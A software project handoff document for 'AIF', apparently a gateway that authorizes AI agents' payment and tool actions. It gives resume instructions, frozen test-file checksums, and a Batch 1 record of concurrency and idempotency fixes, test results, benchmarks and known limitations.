> Resume AIF after the Batch 5 release. Read HANDOFF.md (start with the 'Batch 5 record' and 'Batch 4 record' chapters) and BATCH5_RELEASE_REPORT.md first. Verify the sha256 of aif-enforcement-core-final.zip, extract it into an empty directory, run `npm ci`, then show me the real output of: `npx tsc --noEmit`, `npm test` (expect 316/316), `npm run test:sqlite` (67/67), `sha256sum -c` of the section-16 list (51 files) and the migration checksums. Do not trust any claim until then. Then do ONLY the next batch I give you (the recommendation is HANDOFF 5-G; I decide): no other features, no real integrations, MCP adapters, dashboard or PostgreSQL unless that batch says so, no new migration or dependency without my permission. Open every database through openSqliteBackend with an AIF_ANCHOR_DIR outside the database directory and never bypass the rollback guard. Keep every existing test file byte-identical (checksums in section 16) unless I explicitly authorize a change. Reproduce each risk before you rely on a fix, report real results and failures, do not claim anything that is not tested (D-2: no exactly-once external payments; Argon2 in @noble/hashes is not covered by its audit; MCP scenarios are untested), and update HANDOFF.md before you stop.

3. Environment: Node >= 22.18 (verified on 22.23.4); `npm ci` (runtime: `@noble/hashes` 2.4.0, integrity-pinned; dev: typescript, @types/node); set `AIF_ANCHOR_DIR` (a 0700 directory outside the database directory; a temporary one for test runs). `node:sqlite` prints an ExperimentalWarning on stderr; that is expected. Orientation: read `src/http/server.ts` (route table and pipeline), `src/auth/admin-auth.ts`, `src/gateway.ts` (the Batch 3 methods block and `watchLateResult`), then `test/http/rbac.test.ts` and `test/security/*.test.ts`.
4. Checksums that must never change without the owner's authorization (`sha256sum -c`), as of Batch 5 (unchanged since Batch 4): EVERY file under `test/` (test files, helpers, workers, fixtures), plus the Batch 4 mutation script. The 45 Batch 3 entries are unchanged; the 6 entries marked (Batch 4) are new:
   - `4ca2c89c90dee8b091539b8ed6e4aa893ea0b8d41b4d5f2f6fef66362fc222ce  test/advanced.test.ts`
   - `18c0bdd5e39f54b4ff897bdde28691c5ce20d9bfb6560f31eeaf0d23a86d9b60  test/auth/password.test.ts`
   - `10bcd3efd4733b69ef7c08d5c6de188221fd8a1b09b0b31c2fb6762cc330b54f  test/concurrency.test.ts`
   - `81dcf25402cb9a1b54c0048743eb63079a3f4085fddb4f316f81bdc3f23cc446  test/enforcement.test.ts`
   - `59b613502c5d1f6104f1256f7273d301ba3c2c9b0468a243f186f20448effcbc  test/executions.test.ts`
   - `029a20d9db2ea0ed54023bed1dd399eeddd3c4c0341faee8a1556746c09a7f3b  test/fixtures/batch2.1-closed-db/aif.db`
   - `5b41be74aa5b4b9ee9ff77eba89dceca7c93848248063ac309caa4db62953dc2  test/fixtures/batch2.1-closed-db/anchors/bd8cafa2550f30895cfafca1047d6a1b.anchor.db`
   - `8de2887a238a3d90e294f27343104576ab6542dcd429efd58bb61200aaf5d2ba  test/fixtures/batch2.1-closed-db/fixture.json`
   - `85cc4935911234900a198a9dbc86eda6775f9658918686407de246dc70da9824  test/fixtures/batch2.1-db/aif.db`
   - `8da2cbc73e7d77d975c102d4b3a626dfb19d9d32dff10366d9807d8da622d1b3  test/fixtures/batch2.1-db/anchors/b30b56b528225563035bdbc822cffe1c.anchor.db`
   - `b37a3a008d03aa45dba16cc9cdf235a843f5e0a6b046dd65450416a1e9529745  test/fixtures/batch2.1-db/fixture.json`
   - `360e45688ded5d0ad5792e8313e8ebc28739d30d74f82f98649a9f3259f495e1  test/helpers.ts`
   - `cb6f9d4c21d7bb3fb050df2c3a0cb1920c37f43ac895b790aaefa3ed4c4eba1f  test/http/auth.test.ts`
   - `2057d7dece4c91a19a811cfb89a514cf7634b623fdcc73fd71f1dc7e146aac2a  test/http/cli.test.ts`
   - `37dcdfc414a28f2415cd86e16b7b254857f2051c9ce576ffbc88bda185d6f1d8  test/http/execution.test.ts`
   - `eb9cdc7139a21e07c748bbe982b82679d26a96edcb237aa24586956b019b011b  test/http/harness.ts`
   - `a8af39d1cb38658356e3e6be4ea76079ab3f2f2fc1b6307f0bd25d4288a658ef  test/http/loginload.test.ts`
   - `d1c33d0bda1dd1a63ff92f45f5401e68d9ffc5f811b64b486b5892719b724015  test/http/mp.ts`
   - `7a8beef7b235dde6ad49b87959b21b8acd988f38858febcb0f47819ba135ea00  test/http/multiprocess.test.ts`
   - `95070b845e9c7dade380d417818497094e3cc98689c354e2d8083e0962fd5755  test/http/rbac.test.ts`
   - `72965f7c333e33f86cabd1cf461ba13832e2cd9655b8870cedba6774dd0e77d0  test/http/restore.test.ts`
   - `b960c6c45abf250c747dcbce59affaa16231efd83ad97ba892ec9ea9ae949ec3  test/http/security.test.ts`
   - `e78fbdb175e4acfbd781c8e0064480898cfcfb6604d42fc1ef3ab768f4435a39  test/keys.test.ts`
   - `f3cefca05f04b8fa8e3f1392063dbd8159c4e1847caaec193becbd7542976c1f  test/sqlite/barrier.ts`
   - `12c95e59096bc291fa1ab340002634fccf213456c4c9abe3b080a7ebce1899e3  test/sqlite/crash.test.ts`
   - `7cc49e7afe3b35a99482fabcae66b9f20c25b48325b40cec3ed14334260bd53d  test/sqlite/deterministic.test.ts`
   - `b558643b014d33ea7655c0e818d3f811e74f843c3ce9ddcd8945e29140fe3186  test/sqlite/init.test.ts`
   - `f43f7297c4dad67707bf372088cfc6795d3a0b780bd93497f45927f127ba8178  test/sqlite/migration4.test.ts`
   - `f85e198c0d346cb2bd709d862a876d9e5ff997bca04ca8601a567816b1ef9f57  test/sqlite/migration5.test.ts`
   - `87e6964f29d2d3493bc6e9426b3816aef689f78c95d39f497bae11b071703f18  test/sqlite/migrations.test.ts`
   - `68da3291f886a7641ab1a6996f8e4312ec2994a46e1e103d1f2607c2e266455b  test/sqlite/mp.ts`
   - `cbb4dba2fd5c577f68d24d76f3e866f8ec6ffc18b2b60d0f415912aa5389b8bf  test/sqlite/multiprocess.test.ts`
   - `e374b16bed437fa1a805213fd60624f28f29174b60865b2e3b3a4e9278de9ca7  test/sqlite/persistence.test.ts`
   - `a820af62b3038a5f9b58a6e13185b72ab43e76c30af8ddee4a79cecc3a1bca51  test/sqlite/rb.ts`
   - `909ba0601d57a5001d1878bc9e96121d3f37df0b834b38c96e3a2bdcefd1bcab  test/sqlite/rollback-multiprocess.test.ts`
   - `a4c0dfea6de6f4f659e958fc4a9e6d3da9dad7eb7a36fe5602c6ecde7278f9c9  test/sqlite/rollback.test.ts`
   - `4f93f063490f608c869d2fc28dbb6a95457cd5c6db6dd4080c17c0abc43e9173  test/sqlite/stampede.ts`
   - `0bd55da80088e70dbc22b33ca5c12acb6337a0a3a556d3fb72f6e2482bab60ae  test/sqlite/stores.test.ts`
   - `8f1dd843c9a893ad6809ca927be42af008c3b797fca543f510136bb2f4ace0f3  test/sqlite/transactions.test.ts`
   - `1bce40290c2c72490615a0bd943960e0ed894f367d77d8b99be632f591874c11  test/support/sqlite-default.ts`
   - `baac0ec5d2481356210b8d5bd3c5caa49efe017380a94ac054fd5e27a761d927  test/workers/auth-worker.ts`
   - `c1e5ed526be0c72191497d8da00b540a1ba25ed3a3c1e8617dc1de8cbbf9dc1a  test/workers/http-server-worker.ts`
   - `565c28c7750f137f4646c47539a8e4a8dec8bb0ea44e4f59054801fe11159089  test/workers/init-worker.ts`
   - `3f713a382c6534aeb99d44bad368bd58aaa291f355dfcb68143977fb81ac02b1  test/workers/rollback-worker.ts`
   - `ef8853f83fe8a474052373a03ed7300644820b801d31297960436017c7c483e6  test/workers/worker.ts`
   - `9a54709271bab1ff93060341dafb38cdf53aa2e9bd35adc80ccc88546fbb132e  test/security/authz.test.ts` (Batch 4)
   - `58076259b7bfe09d0bb16574b71c26cbf78ddd1dcc52080a111ea1af64bf8285  test/security/concurrency.test.ts` (Batch 4)
   - `ce1acdced9e4b6257cfa218a0ac1558e46833a41e08142c3afecb244ae371962  test/security/failure.test.ts` (Batch 4)
   - `068ed866e35d2069a46529a851eb8228f41e988913be5cbeb58879094b7ede7d  test/security/input-ai.test.ts` (Batch 4)
   - `9922786d2a6942a058f5674f1d32661d9c6c61c6a99b82da4e21d8c785255a82  test/workers/chaos-worker.ts` (Batch 4)
   - `2cdc570f89d9f66076a44bc831afa2dfe449c395d595ead590a7e49f62d3201e  repro/mutation-check-batch4.py` (Batch 4)
   - Changed with authorization so far: `test/sqlite/persistence.test.ts` (Batch 2.1, 2.1-D), `test/sqlite/migrations.test.ts` (Batch 2.1 closure, 2.2-D; and Batch 3, 3-A), `test/sqlite/migration4.test.ts` (Batch 3, 3-A). Batch 4 changed no existing test file.
   - Frozen migration checksums (`sha256(id|name|sql)`): 1 `9e7cfa211d547474593abbcd2391ade73b843cef8bb32ae3bb9096bfcd8d9b17`, 2 `29c81fde8405ef1707a5f79bfac7c25af4739fa3a5eafe6d56a1110ec213cd4b`, 3 `62e9741a091f9d735f6e82772f02cfbf01b5db0988730faa88b8d06e972de455`, 4 `5807ded06af8b09f5abd4c7d8a3f047320a1174296dbcdbdb22dfda261000415`, 5 `117bbf17905b04bebf0bdcb51fb170fddd8b2531de99f116d0aaac8e622df472`.

---------------------------------------------------------------------------------------------------

# Appendix A — Batch 1 record (written at the end of Batch 1; kept for the history)

*Statements here about "single process only" and "lost on restart" describe the in-memory backend and are superseded by Batch 2 for the SQLite backend. Section references inside this appendix refer to this appendix.*

### A.1. Completed work (Batch 1)

| # | Requirement | Status | Evidence |
|---|---|---|---|
| 1 | Concurrent approval execution: atomic consumption, no simultaneous executions/replay | **Done** | repro R1: 6 payments -> 1. `test/concurrency.test.ts` (approval tests + randomized schedules) |
| 2 | Timeout ambiguity: execution state machine; spend not released while UNKNOWN; no duplicate payments on retry | **Done** | repro R2/R3/R4/R6. `test/executions.test.ts`, `test/concurrency.test.ts` |
| 3 | Token replay: one token = one execution; concurrent consumption tested; not dependent on timing | **Done (single process)** | repro R5; "R5 regression", "unknown to other instance", ledger unit tests, randomized `token` scenario |
| 4 | Preserve the 39 original tests unmodified, public API, zero-dependency in-memory mode | **Done** | `sha256sum -c` identical for `test/enforcement.test.ts`, `test/advanced.test.ts`, `test/helpers.ts`; 39/39 pass; still zero runtime dependencies |
| 5 | Reproduce before fixing; run original + new tests; clean type-check; report actual results | **Done** | section 6 below; `repro/RESULTS-before-vs-after.txt` |

**What "Done" does NOT mean:** the guarantees are for ONE process with in-memory state (section 9). Nothing here survives a restart.

### A.2. Incomplete / not started (do not assume any of this exists)

- Persistence of any kind (policies, approvals, audit, agents, execution ledger, idempotency keys, spend) -> **Batch 2**.
- Cross-process / multi-instance safety -> needs Batch 2's shared store.
- HTTP API, administrator authentication over HTTP, rate limiting at the HTTP edge, database migrations, backup/recovery -> later batches.
- Dashboard (Phase 4 UI), real integrations (GoHighLevel, n8n, Make, MCP, Slack, Teams, email, payment gateways): none; only `SimulatedAdapter` / `UnconfiguredAdapter`.
- Everything listed under "Not built" in `README.md` (impact/baseline refinements, policy conflict inspector, approval delegation, emergency CRITICAL workflow, retention policies, etc.).
- Integration with the owner's own repository: **never possible so far** (no repo was ever uploaded; `/mnt/user-data/uploads` was empty every time). Do not claim to have mapped it.

### A.3. Files modified / created vs the 39-test baseline

Modified (small, additive unless noted):
- `src/gateway.ts` (+184/-34) — core of the work: `claim()`, `commitSync()`, rewritten `execute()`, `watchLateResult()`, `recoverExecutions()`, `housekeeping()`, `resolveExecution()/listExecutions()`, in-flight duplicate check in `inspect()`. `commit()` is now: awaits first (impact), then ONE synchronous commit, then notification.
- `src/approvals.ts` (+9/-1) — `consume(id)` is now an atomic compare-and-set returning `boolean` (was `void`).
- `src/types.ts` (+14/-1) — `ExecState`, `Outcome.executionState`, permissions `execution:read`, `execution:resolve`.
- `src/registry.ts` (+4/-4) — those two permissions added to the role matrix (ORG_ADMIN/SUPER_ADMIN/SECURITY_ENGINEER both; SECURITY_ANALYST/AUDITOR read only; APPROVER none).
- `src/adapters.ts` (+9/-1) — `AdapterContext` gains `executionId`, `idempotencyKey`, `signal`; new `AdapterRejected` error.
- `src/index.ts` — exports `ExecutionLedger`, `TRANSITIONS`, `AdapterRejected`.
- `bench/bench.ts` — authorize-only refunds now vary the operation (identical pending refunds are correctly blocked now).
- `README.md` — status + a "Batch 1" section.

New:
- `src/executions.ts` — `ExecutionLedger` (state machine, replay guard, O(1) duplicate lookup, O(expired) expiry).
- `test/concurrency.test.ts` (19 tests), `test/executions.test.ts` (10 tests).
- `repro/batch1-repro.ts` (before/after reproductions; run against ANY core dir), `repro/RESULTS-before-vs-after.txt`, `repro/mutation-check.py`.
- `HANDOFF.md`.

Untouched: all other `src/*.ts`, `test/enforcement.test.ts`, `test/advanced.test.ts`, `test/helpers.ts`, `package.json`, `tsconfig.json`.

### A.4. Security decisions (and why)

1. **One atomic commit step.** `claim()` has no `await`. All checks first (agent epoch/status, kill switch, session taint snapshot, in-flight duplicate, idempotency key, daily spend), then the approval compare-and-set as the first (and only failable) mutation, then idempotency record + spend reservation + ledger record, which cannot fail. Everything asynchronous (impact lookup) happens BEFORE it; the notifier runs AFTER it. Rationale: the original bug was an `await` between "validate" and "consume". Atomicity comes from the claim being one synchronous unit, not from timing.
2. **Evaluate, then re-verify.** `inspect()` still produces the informative decision; `claim()` re-checks everything that could have changed (agent epoch, org kill switch, session taint count, duplicates, spend) so a request evaluated against stale state is refused, and refusing changes nothing.
3. **Execution state machine** (`src/executions.ts`): `PENDING -> EXECUTING -> SUCCEEDED | FAILED | UNKNOWN`; `UNKNOWN -> SUCCEEDED | FAILED`; terminals are final; illegal transitions throw. One token = one record (id = jti).
4. **Token consumption is `begin()`**: an atomic `PENDING -> EXECUTING` compare-and-set that also enforces expiry. A token with no ledger record (other instance, before a restart, pruned) is refused `TOKEN_UNKNOWN` (fail closed). The old `usedJti` set is gone.
5. **Timeout/ambiguity => UNKNOWN, never "cancelled".** Spend stays reserved, the idempotency key stays consumed, identical operations are refused (`UNRESOLVED_EXECUTION`), an incident is raised, nothing is retried. `AbortSignal` is passed but is cooperative only. A late adapter success is recorded (UNKNOWN -> SUCCEEDED + audit); a late failure proves nothing and stays UNKNOWN.
6. **What proves "nothing happened":** only `AdapterRejected` (adapter's explicit proof) or a `read` tool (no side effects by definition; retry-safe). Any other failure of a side-effecting tool, including an adapter result that fails validation, is UNKNOWN.
7. **Reconciliation is human-only.** `resolveExecution(userId, orgId, id, 'SUCCEEDED'|'FAILED', note)` needs `execution:resolve`, an evidence note, state UNKNOWN; FAILED releases the spend; both are audited. The old idempotency key stays consumed (a deliberate retry needs a new key).
8. **In-flight duplicate rule.** An identical (org, agent, tool, args-hash) side-effecting operation that is PENDING/EXECUTING/UNKNOWN blocks another identical one, regardless of idempotency key. This stops the classic "client timed out and retried with a new key" duplicate payment. Cost: legitimate identical concurrent operations are serialized (second gets `IN_FLIGHT_DUPLICATE`, retry after the first finishes).
9. **Reservation lifecycle.** Spend is reserved at claim. Released ONLY on: definitive FAILED, authorization expired unused, integration unavailable (nothing sent), or admin-confirmed FAILED. Never on UNKNOWN. Expired-unused authorizations are reaped by `housekeeping()` at the start of every `authorize()` (fixes the leak found in R6).
10. **Crash recovery within a process:** `recoverExecutions()` turns EXECUTING records older than `2*adapterTimeoutMs+5s` into UNKNOWN (+ audit + incident). Call it periodically; it also prunes finished records older than 24 h.
11. **Idempotency key semantics:** a consumed key stays consumed forever (even after FAILED), like payment APIs: the same key never produces a second operation.
12. **Adapters should forward `executionId` + `idempotencyKey` downstream** so the downstream system deduplicates a retry too. Our guarantees cannot extend beyond the adapter boundary on their own.

### A.5. Test commands and results (actual, last run)

```bash
node --version        # v22.22.2 (needs >= 22.18: runs TypeScript natively)
npm install           # dev-only: typescript, @types/node
npm test              # all tests
node --test test/enforcement.test.ts   # original (29)
node --test test/advanced.test.ts      # original (10)
node --test test/concurrency.test.ts   # new (19)
node --test test/executions.test.ts    # new (10)
npx tsc --noEmit      # strict type-check
node repro/batch1-repro.ts .                        # reproductions against this tree
node repro/batch1-repro.ts /path/to/baseline        # against the original code
python3 repro/mutation-check.py                     # breaks each fix in a temp copy; all mutants must be CAUGHT
node bench/bench.ts
```

| Check | Result |
|---|---|
| `npm test` | **68 tests, 68 pass, 0 fail, 0 cancelled** (~8 s) |
| original suites (39) | 39/39 pass, files byte-identical to baseline (sha256 verified) |
| `npx tsc --noEmit` | **exit 0**, no errors (strict, `erasableSyntaxOnly`) |
| reproductions, baseline | **5 of 6 vulnerable** |
| reproductions, fixed tree | **0 of 6 vulnerable** |
| mutation check | **10 of 10 mutants caught, 0 survived** |

Failures/mistakes during development (all resolved, listed for honesty):
- Two of my new tests initially failed because of test-design mistakes (a 750 refund was blocked by the 100 daily limit before an approval could exist; `transition()` on a terminal state throws by design). Fixed in the tests, not the code.
- Mutation testing found a **real gap**: removing the in-flight duplicate check inside `claim()` was not caught (the same check in `inspect()` masked it). Added a same-tick test; now caught.
- Two of my own assertions were vacuous (`|| true`); replaced with real ones.
- The benchmark exposed a **scaling bug** I introduced: duplicate lookup and expiry scanned all active records on every call (cost grew with unexecuted authorizations). Fixed with an expiry queue and an index by operation; numbers below are after the fix.
- R3 initially showed "0 paid": not a bug, the circuit breaker (5 violations) suspended the agent before the winning request executed. R3 now disables the breaker to isolate the spend race; a separate test covers the breaker interplay.

### A.6. Reproductions: before vs after (`repro/batch1-repro.ts`)

| ID | Scenario | Baseline | Fixed |
|---|---|---|---|
| R1 | one approval, 6 concurrent submissions | 6 payments | **1** |
| R2 | one idempotency key, 6 concurrent submissions | 6 payments | **1** |
| R3 | daily limit 100, 6 concurrent refunds of 60 | 360 paid | **60** |
| R4 | timeout, then retry with NEW key (limit 100, refund 60) | 2 payments, 120 total | **1 payment (60)**, retry refused |
| R5 | one token, 6 concurrent executes | 1 (held only by call ordering) | **1** (atomic) |
| R6 | authorization never executed, then refund 60 (limit 100) | refused forever (reservation leaked) | **EXECUTED** |

### A.7. Benchmark (in-process, single process, in-memory, HMAC + hash-chain audit on every call, 20,000 calls)

| Path | p50 | p95 | p99 | throughput | baseline p50/p99 |
|---|---|---|---|---|---|
| authorize only, read | 0.066 ms | 0.121 ms | 0.198 ms | ~10.4k/s | 0.065 / 0.270 |
| authorize only, refund | 0.081 ms | 0.146 ms | 0.292 ms | ~8.7k/s | 0.070 / 0.188 |
| authorize + execute + simulated adapter | 0.134 ms | 0.250 ms | 0.448 ms | ~5.5k/s | 0.097 / 0.312 |

The full path is ~40% slower at p50 than the baseline (ledger + claim + state machine). No network, no database: not representative of a deployment.

### A.8. Public API changes (all additive except one)

- Added: `Firewall.executions`, `Firewall.listExecutions()`, `Firewall.resolveExecution()`, `Firewall.recoverExecutions()`; `Outcome.executionState`; new finding codes `IN_FLIGHT_DUPLICATE`, `UNRESOLVED_EXECUTION`, `TOKEN_UNKNOWN`, `AGENT_CHANGED`, `SESSION_STATE_CHANGED`; new audit types `execution.expired`, `execution.recovered`, `execution.late_result`.
- Changed: `ApprovalStore.consume(id)` now returns `boolean`. Audit entry `approval.requested` is now written AFTER the decision entry (order only).
- Behavior change: a failed adapter call on a side-effecting tool now returns `status: 'FAILED_CLOSED'` with `executionState: 'UNKNOWN'` and keeps the reservation (previously the spend was released).

### A.9. Known limitations (read before relying on this)

1. **Single process only.** `claim()` and `begin()` are atomic because they are synchronous JavaScript, not because of any lock. Two processes sharing nothing cannot coordinate; Batch 2's store must implement the same compare-and-set / transaction semantics.
2. **All state is in memory and lost on restart**, including UNKNOWN executions, idempotency keys, spent totals and consumed approvals. After a restart the firewall has no memory that a payment was ambiguous, so a retry could pay twice. **This is the main reason persistence is Batch 2.**
3. Tokens issued before a restart are refused (`TOKEN_UNKNOWN`), which is safe; but approvals are also lost.
4. Downstream deduplication depends on each adapter forwarding `executionId`/`idempotencyKey`. A timeout still means the money may have moved.
5. `read` tools are treated as side-effect free. A mislabeled tool (a "read" that mutates) would be retried without protection. Tool kind is declared in the catalog.
6. The in-flight rule is conservative: identical concurrent operations from different sessions/users of the same agent are serialized.
7. Expiry reaping assumes a monotonic clock and a constant token TTL (it stops at the first unexpired record). Clock regressions only delay reaping (reservations held longer); they do not weaken safety.
8. `housekeeping()` runs inside `authorize()`; a process that stops receiving requests reaps nothing until `recoverExecutions()` is called. The ledger is pruned at most once a minute, 24 h retention.
9. The circuit breaker counts high-severity blocks; a burst of racing duplicates can trip it and suspend the agent before the winning request executes (it fails closed; verified).
10. All pre-existing limitations in `README.md` still apply (heuristic injection detection, syntactic SSRF guard, single HMAC key, in-memory rate/loop windows and baselines, etc.).

### A.10. Out-of-scope work found in the working tree (quarantined, NOT part of Batch 1)

In the turn before Batch 1 was defined, work was started on a SQLite backend, an HTTP server + CLI, admin tokens and a ports refactor. It violated the "Batch 1 only" rule once the rule was given, so it was **removed from this tree** and saved separately as `aif-wip-batch2-UNVERIFIED.zip`.
- Status: unreviewed and not release-quality. Its own suite (33 tests) had **4 failing tests** at the last run, root causes not investigated: SQLite tenant-isolation constraint test; the "one approval = one execution" test on both backends (probably because Batch 1's design returns `IN_FLIGHT_DUPLICATE` for most losers where that WIP expected `APPROVAL_REUSED`; unverified); lock-contention fail-closed test.
- Use it as reference material only (schema, migrations runner with checksums, SQLite `claim()` transaction sketch, backup/verify helpers). Do not merge it; re-derive Batch 2 against the Batch 1 design in this tree.
